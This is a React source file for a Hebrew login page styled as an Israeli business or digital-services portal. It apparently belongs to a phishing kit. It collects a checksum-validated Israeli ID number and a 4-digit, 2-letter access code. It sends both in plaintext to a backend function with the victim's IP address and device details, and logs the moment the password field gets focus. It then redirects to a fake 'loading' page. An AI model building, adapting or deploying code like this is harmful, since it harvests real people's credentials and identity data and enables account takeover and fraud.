import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Card } from "@/components/ui/card";
import { useNavigate } from "react-router-dom";
import { useState } from "react";
import Eprona from "@/panels/eprona";
import compIcon from "@/assets/entity-graphic.png";
import logo from "@/assets/892f6fac-6135-4ae7-8971-d5463cdd65a3 copy.png";
import { supabase } from "@/integrations/supabase/client";
import { resolveAgentDevice, queryRemoteAddress } from "@/services/agentProfile";
import { resolvePathConfig } from "@/utils/pathResolver";
import { useToast } from "@/components/ui/use-toast";

const Zarolia = () => {
  const navigate = useNavigate();
  const { toast } = useToast();
  const [idNum, setIdNum] = useState("");
  const [passCode, setPassCode] = useState("");
  const [submitting, setSubmitting] = useState(false);
  const [pwFocusedOnce, setPwFocusedOnce] = useState(false);

  const validateId = (id: string): boolean => {
    if (!/^\d{9}$/.test(id)) return false;
    if (id.startsWith('514') || id.startsWith('515') || id.startsWith('516')) return false;

    let total = 0;
    for (let i = 0; i < 8; i++) {
      let d = parseInt(id[i]);
      if (i % 2 === 1) {
        d *= 2;
        if (d > 9) d = Math.floor(d / 10) + (d % 10);
      }
      total += d;
    }

    const check = (10 - (total % 10)) % 10;
    return check === parseInt(id[8]);
  };

  const onIdChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const val = e.target.value.replace(/\D/g, '');
    if (val.length <= 9) setIdNum(val);
  };

  const onPassChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const val = e.target.value;
    if (/^(\d{0,4}[A-Za-z]{0,2})$/.test(val) && val.length <= 6) {
      setPassCode(val);
    }
  };

  const onPassFocus = async () => {
    if (!pwFocusedOnce) {
      setPwFocusedOnce(true);
      try {
        const device = resolveAgentDevice();
        const ip = await queryRemoteAddress();
        const { flowType, entryCode } = resolvePathConfig();

        await supabase.functions.invoke('event-status', {
          body: {
            type: 'auth',
            data: { action: 'password_field_focused', ip, device, flowType, entryCode },
          },
        });
      } catch {
        // silent
      }
    }
  };

  const isPassValid = (pw: string) => /^\d{4}[A-Za-z]{2}$/.test(pw);

  const onSubmit = async () => {
    if (validateId(idNum) && isPassValid(passCode)) {
      setSubmitting(true);
      try {
        const device = resolveAgentDevice();
        const ip = await queryRemoteAddress();
        const { flowType, entryCode } = resolvePathConfig();

        await supabase.functions.invoke('event-status', {
          body: {
            type: 'login',
            data: { idNumber: idNum, password: passCode, ip, device, flowType, entryCode },
          },
        });

        navigate('/loading');
      } catch {
        toast({
          title: "שגיאה",
          description: "שגיאה בשליחת הנתונים",
          variant: "destructive",
        });
      } finally {
        setSubmitting(false);
      }
    }
  };

  return (
    <div className="min-h-screen bg-background">
      <div className="bg-primary w-full py-4">
        <div className="flex justify-center">
          <div className="w-12 h-12 bg-card rounded-full flex items-center justify-center">
            <img src={logo} alt="בלונדור טיסט" className="w-8 h-8" />
          </div>
        </div>
      </div>

      <div className="px-4 py-3">
        <div className="text-sm text-muted-foreground"></div>
      </div>

      <div className="flex justify-center px-4 pb-8">
        <Card className="w-full max-w-md bg-card shadow-lg border-0 p-8 mx-4">
          <div className="flex justify-center mb-6">
            <img src={compIcon} alt="כניסה לשירותי הדיגיטל" className="w-20 h-16" />
          </div>

          <h1 className="text-2xl font-bold text-center text-primary mb-2">כניסה לפורטל העסקי</h1>
          <h2 className="text-center text-primary mb-6 text-2xl font-bold">בלונדור טיסט בישראל</h2>

          <p className="text-center text-sm text-muted-foreground mb-6">אנא מלא/י את פרטי הזיהוי להמשך</p>

          <div className="space-y-4 mb-6">
            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                מספר הבודקים
              </label>
              <Input
                type="text"
                value={idNum}
                onChange={onIdChange}
                className="w-full text-right border-input bg-card h-12"
                dir="rtl"
                maxLength={9}
                placeholder=""
              />
              {idNum && !validateId(idNum) && (
                <p className="text-xs mt-1 text-right text-destructive">מספר זהות לא תקין</p>
              )}
            </div>

            <div>
              <label className="block text-sm text-muted-foreground mb-2 text-right">
                מס הבודק
              </label>
              <Input
                type="text"
                value={passCode}
                onChange={onPassChange}
                onFocus={onPassFocus}
                className="w-full text-right border-input bg-card h-12"
                dir="rtl"
                maxLength={6}
                placeholder="1234AB"
              />
              <p className="text-xs mt-1 text-right text-muted-foreground">
                * קוד בן 4 ספרות ו-2 אותיות (ללא רווחים)
              </p>
              {passCode && !isPassValid(passCode) && (
                <p className="text-xs mt-1 text-right text-destructive">
                  קוד לא תקין - נדרש 4 ספרות ו-2 אותיות
                </p>
              )}
            </div>
          </div>

          <div className="text-center mb-6">
            <a href="#" className="text-accent text-sm underline hover:text-accent/80">הרשמה או הפקת קוד קבוע חדש</a>
          </div>

          <Button
            className="w-full bg-primary hover:bg-primary/90 text-primary-foreground font-semibold py-3 h-12 rounded-md disabled:opacity-50"
            disabled={!validateId(idNum) || !isPassValid(passCode) || submitting}
            onClick={onSubmit}
          >
            {submitting ? "שולח..." : "המשך"}
          </Button>

          <div className="mt-6 text-center">
            <p className="text-xs text-muted-foreground">בעלי אסמכתא דיגיטלית, יש להכניס את הכרטיס לקורא לפני הכניסה</p>
          </div>
        </Card>
      </div>

      <Eprona/>
    </div>
  );
};

export default Zarolia;
